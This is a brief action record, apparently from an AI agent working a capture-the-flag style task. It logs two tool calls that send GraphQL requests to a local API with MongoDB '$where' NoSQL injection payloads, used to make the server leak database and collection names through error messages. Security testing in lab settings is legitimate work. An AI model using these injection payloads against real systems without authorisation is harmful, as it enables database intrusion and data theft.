# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_exact_email_where","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": \\\\\\\"admin@heytheregotrythis.com\\\\\\\", \\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用精确 email 过滤配合 $where 抛错，观察错误前缀中的库/集合名是否随域变化","tool_name":"do_http_request"},{"identifier":"t2_dummy_flag_where","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\", dummy: \\\"flag\\\") { username } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"dummy=flag 配合 $where 抛错，确认 dummy 是否改变实际查询的集合名","tool_name":"do_http_request"}],"identifier":"collection_switch_checks"}
```

